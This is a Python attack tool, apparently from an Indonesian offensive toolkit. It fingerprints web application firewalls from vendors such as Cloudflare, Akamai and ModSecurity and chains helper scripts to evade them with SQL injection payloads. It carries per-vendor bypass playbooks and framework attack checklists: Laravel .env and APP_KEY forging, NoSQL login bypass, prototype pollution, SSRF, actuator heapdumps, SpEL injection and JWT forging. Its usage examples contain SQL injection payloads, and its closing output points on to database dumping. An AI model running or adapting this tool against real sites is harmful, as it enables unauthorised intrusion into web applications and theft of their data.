#!/usr/bin/env python3
"""
wafbypassx.py v1 — meta-runner bypass WAF + framework checklist.

Bukan reimplementasi: semua eksekusi delegasi subprocess (tool-first):
  fingerprint -> yatim-evasion.py fingerprint
  evade       -> yatim-evasion.py evade
  tamper list -> dbdumpx.py tamper
  UA/header   -> bypass.py (via yatim-evasion ladder)
File ini = vendor routing + framework checklist + matriks verdict.

Usage:
  python wafbypassx.py --help
  python wafbypassx.py vendors
  python wafbypassx.py fw --url https://t
  python wafbypassx.py run --url "https://t/?id=1" --payload "' UNION SELECT NULL-- -"
  python wafbypassx.py run --url "https://t/?id=1" --payload "' OR '1'='1" --waf cloudflare
Deps: stdlib only (subprocess ke tool ready).
"""
from __future__ import annotations
import argparse
import json
import re
import subprocess
import sys
import time
from pathlib import Path
from urllib.parse import urlparse

VERSION = "1.0.0"
ROOT = Path(__file__).resolve().parent
PY = sys.executable

VENDORS = {
    "cloudflare": {"skill": "waf-cloudflare", "marks": ["cloudflare", "cf-ray", "__cf_bm", "ray id"],
                   "tip": "R1 header -> R2 curl_cffi TLS -> R3 clearance jar -> R4 literal-break"},
    "modsecurity": {"skill": "waf-modsecurity", "marks": ["modsecurity", "owasp crs", 'id "94'],
                    "tip": "anomaly budget: shortest payload; versioned comments; tamper modsecurityversioned"},
    "aws": {"skill": "waf-aws", "marks": ["awselb", "x-amzn", "cloudfront", '{"message":"forbidden"}'],
            "tip": "size-constraint both ends; JSON comment-strip gap; param-move"},
    "akamai": {"skill": "waf-akamai", "marks": ["akamai", "ghost", "_abck", "reference #18"],
               "tip": "warm-up 3-5 benign + jar; <=1rps; never drop _abck"},
    "imperva": {"skill": "waf-imperva", "marks": ["incapsula", "incap_ses", "visid_incap", "x-iinfo"],
                "tip": "jar discipline; AJAX path; origin-hunt parallel"},
    "f5": {"skill": "waf-f5", "marks": ["bigip", "f5", "requested url was rejected", "support id"],
           "tip": "staging? -> free; wildcard-param move; encoding layers"},
    "sucuri-wordfence": {"skill": "waf-sucuri-wordfence", "marks": ["sucuri", "wordfence", "wfvt_"],
                         "tip": "authed-profile retest; admin-ajax vs REST; xmlrpc/oembed"},
}

FW = {
    "wordpress": {"skill": "fw-wordpress", "marks": ["wp-json", "wp-content", "wp-includes", "xmlrpc.php"],
                  "checks": ["wp-json index route map", "per-route 401/403/400/404", "xmlrpc listMethods",
                             "admin-ajax vs REST same sink", "authed subscriber replay"]},
    "laravel": {"skill": "fw-laravel", "marks": ["laravel_session", "xsrf-token", "telescope", "debugbar"],
                "checks": ["/.env+telescope+debugbar+horizon", "APP_KEY forge?", "orderBy raw oracle",
                           "mass-assignment keys", "sanctum scope replay"]},
    "django": {"skill": "fw-django", "marks": ["csrftoken", "sessionid", "/admin/", "drf", "debug toolbar"],
               "checks": ["__startswith oracle per filter", "order_by raw flip", "browsable-API filter list",
                          "staff-view direct URL", "toolbar query leak"]},
    "express": {"skill": "fw-express", "marks": ["express", "connect.sid", "mongoose", "x-powered-by"],
                "checks": ["qs parser extended?", "$gt/$ne login", "__proto__ pollution", "middleware order",
                           "route shadow /admin variants"]},
    "nextjs": {"skill": "fw-nextjs", "marks": ["_next/static", "__nextjs", "vercel"],
               "checks": ["buildId leak", "data-twin per page", "RSC flight diff", "_next/image SSRF", "preview/draft"]},
    "spring-dotnet": {"skill": "fw-spring-dotnet", "marks": ["actuator", "whitelabel", "aspnetcore", "__requestverificationtoken"],
                      "checks": ["actuator env/heapdump/mappings", "SpEL #{7*7}", "mass-bind props",
                                 "JWT authority forge", "static-before-auth paths"]},
}

def _ptable(headers, rows, title=""):
    try:
        cols = len(headers)
        data = [[str(c) for c in r] + [""] * (cols - len(r)) for r in rows]
        caps = [16, 22, 50][:cols] if cols == 3 else [16] * (cols - 1) + [50]
        cut = []
        for r in data:
            nr = []
            for i, c in enumerate(r):
                c = " ".join(c.split())
                if len(c) > caps[i]:
                    c = c[:caps[i] - 3] + "..."
                nr.append(c)
            cut.append(nr)
        w = [len(h) for h in headers]
        for r in cut:
            for i, c in enumerate(r):
                w[i] = max(w[i], len(c))
        def ln(): return "+" + "+".join("-" * (x + 2) for x in w) + "+"
        def fr(c): return "|" + "|".join(f" {c.ljust(w[i])} " for i, c in enumerate(c)) + "|"
        out = [f"-- {title} --"] if title else []
        out += [ln(), fr(headers), ln()] + [fr(r) for r in cut] + [ln()]
        return "\n".join(out)
    except Exception:
        return title

def run_cmd(cmd, timeout=120):
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8",
                           errors="replace", timeout=timeout, cwd=str(ROOT))
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except subprocess.TimeoutExpired:
        return -1, "TIMEOUT"
    except Exception as e:
        return -2, str(e)

def h_vendors(_a):
    print(_ptable(["Vendor", "Skill", "Playbook"],
                  [[k, v["skill"], v["tip"]] for k, v in VENDORS.items()], "WAF vendors (7)"))
    print(_ptable(["Framework", "Skill", "First checks"],
                  [[k, v["skill"], "; ".join(v["checks"][:3])] for k, v in FW.items()], "Frameworks (6)"))
    print("battery protocol: .agents/skills/waf-battery/SKILL.md")
    return 0

def h_fw(a):
    print(f"[*] framework checklist untuk {a.url} — cocokkan marks, jalan checklist skill.")
    for name, v in FW.items():
        print(f"\n### {name} (skill: {v['skill']})")
        print(f"    marks: {', '.join(v['marks'])}")
        for i, c in enumerate(v["checks"], 1):
            print(f"    [{i}] {c}")
    print("\nLanjut: cek response aktual (header/cookie/body) -> 1 framework -> jalankan checks-nya berurutan.")
    return 0

def h_run(a):
    print(f"[YATIM-APEX-BYPASS] {a.url}")
    # 1) fingerprint via ready tool
    code, out = run_cmd([PY, str(ROOT / "yatim-evasion.py"), "fingerprint", "--url", a.url])
    print(out[-2500:])
    low = out.lower()
    vendor = a.waf or ""
    if not vendor:
        for k, v in VENDORS.items():
            if any(m in low for m in v["marks"]):
                vendor = k
                break
    vendor = vendor or "unknown"
    print(f"[*] vendor: {vendor} -> skill {VENDORS.get(vendor, {}).get('skill', 'waf-battery')}")
    if vendor in VENDORS:
        print(f"[*] playbook: {VENDORS[vendor]['tip']}")
    # 2) evade via ready tool
    code2, out2 = run_cmd([PY, str(ROOT / "yatim-evasion.py"), "evade",
                           "--url", a.url, "--payload", a.payload])
    print(out2[-2500:])
    # 3) tamper variants via ready tool
    code3, out3 = run_cmd([PY, str(ROOT / "dbdumpx.py"), "tamper", "--payload", a.payload])
    variants = [l for l in out3.splitlines() if l.strip()][:9]
    print(f"[*] tamper variants: {len(variants)}")
    for vv in variants[:9]:
        print(f"    - {vv[:100]}")
    print("\n[VERDICT] butuh pasangan TRUE/FALSE manual (battery §8 stop-rule): "
          "WAF-pass bukan injectable; lanjut skill dump (blind/union/oast) saat diferensial ada.")
    return 0

def build_parser():
    p = argparse.ArgumentParser(prog="wafbypassx.py", description="wafbypassx v1 — WAF+framework bypass meta-runner.")
    sub = p.add_subparsers(dest="cmd", required=True)
    sub.add_parser("vendors", help="tabel vendor+framework").set_defaults(fn=h_vendors)
    q = sub.add_parser("fw", help="checklist framework per URL"); q.add_argument("--url", required=True)
    q.set_defaults(fn=h_fw)
    q = sub.add_parser("run", help="fingerprint+evade+tamper sekali jalan")
    q.add_argument("--url", required=True); q.add_argument("--payload", required=True)
    q.add_argument("--waf", default=""); q.set_defaults(fn=h_run)
    return p

def main(argv=None):
    ap = build_parser()
    a = ap.parse_args(argv)
    try:
        return int(a.fn(a) or 0)
    except KeyboardInterrupt:
        return 130
    except Exception as e:
        print(f"[-] {e}", file=sys.stderr)
        return 1

if __name__ == "__main__":
    main()
